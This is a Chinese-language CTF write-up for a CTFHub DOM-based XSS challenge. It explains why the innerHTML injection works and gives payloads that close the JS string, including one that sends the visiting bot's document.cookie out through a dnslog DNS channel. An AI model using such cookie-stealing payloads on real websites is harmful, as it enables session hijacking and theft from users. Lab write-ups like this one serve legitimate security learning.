---
layout: post
title: CTFHub DOM反射XSS Writeup
date: "2026-12-01 18:50:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, xss, web]
---

## 一、学习环境

- 靶机：CTFHub技能树XSS DOM反射
- 地址：http://challenge-32d65af67eea331f.sandbox.ctfhub.com:10800
- 外带通道：dnslog.cn
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，XSS
- 考点：DOM型XSS、innerHTML、JS字符串闭合、DNS外带

## 三、解题思路

页面把text参数写进一个p标签，但服务端没有拼接，真正赋值发生在前端：

```
$("#text")[0].innerHTML = '参数内容';
```

这里有两个关键点。第一，值是塞进单引号字符串里的，payload要先闭合这个字符串。第二，赋值走innerHTML，浏览器不会执行插入的script标签，所以要换事件型标签，或者干脆闭合字符串后直接写JS。

flag仍在bot的cookie里，最后用DNS带出来。

## 四、解题步骤

1、确认反射位置。访问：

```
http://靶机/?text=abc
```

页面源码里看到innerHTML的赋值语句，参数被放在单引号中间。

2、先试标签型payload，验证innerHTML不执行script：

```
<img src=x onerror=alert(1)>
```

这条能弹窗，说明事件型标签可用；换成script就不行。

3、构造闭合型payload，闭合单引号后直接执行JS：

```
';new Image().src="http://"+document.cookie.replace(/[^a-zA-Z0-9]/g,"")+".你的dnslog域名/";//
```

开头的单引号闭合原字符串，末尾两个斜杠把剩下的部分注释掉。

4、把带payload的完整URL提交到/submit，bot会访问。

5、读dnslog记录，去掉非字母数字后还原出ctfhub{...}。

6、提交flag，平台返回正确。

## 五、踩坑记录

**坑一：script标签不执行**

现象：text参数里写script，页面代码里能看到，但不弹窗。

原因：innerHTML插入的script不会被执行，这是浏览器的安全设计。

解决：改用img的onerror这类事件属性，或者闭合字符串直接写JS。

**坑二：直接放img被吞掉**

现象：把img标签塞进参数，没反应。

原因：参数处在JS的单引号字符串里，标签被当成普通文本。

解决：先用单引号闭合字符串，再写代码，末尾用两个斜杠注释掉原有残余。

**坑三：外带没记录**

现象：payload提交了，dnslog一直空。

原因：字符串没闭合，整段被当成文本；或者cookie里的特殊字符让主机名非法。

解决：确认闭合，再用replace清理成合法主机名。

## 六、问题与解答

**问：DOM型和反射型的区别。**

答：反射型由服务端把参数拼进HTML；DOM型是服务端返回固定页面，由前端JS读取参数再写进DOM，payload不经过服务端。

**问：为什么script不执行而img能执行。**

答：innerHTML插入的script不会触发执行，但插入img时会去加载图片，加载失败触发onerror，事件代码就跑起来了。

**问：为什么要闭合单引号。**

答：参数被放在JS字符串里，不闭合的话你写的东西全是字符串内容，不会被当成代码。

**问：末尾的两个斜杠有什么用。**

答：把赋值语句剩下的收尾部分注释掉，避免语法错误导致整段脚本不执行。

## 七、总结

1、DOM型看前端代码，不要只盯着服务端回显。
2、innerHTML是常见的注入点，script不执行，事件属性可以。
3、字符串上下文要先闭合再写代码，注意注释掉残余。
4、flag在bot手里，外带通道优先选DNS。
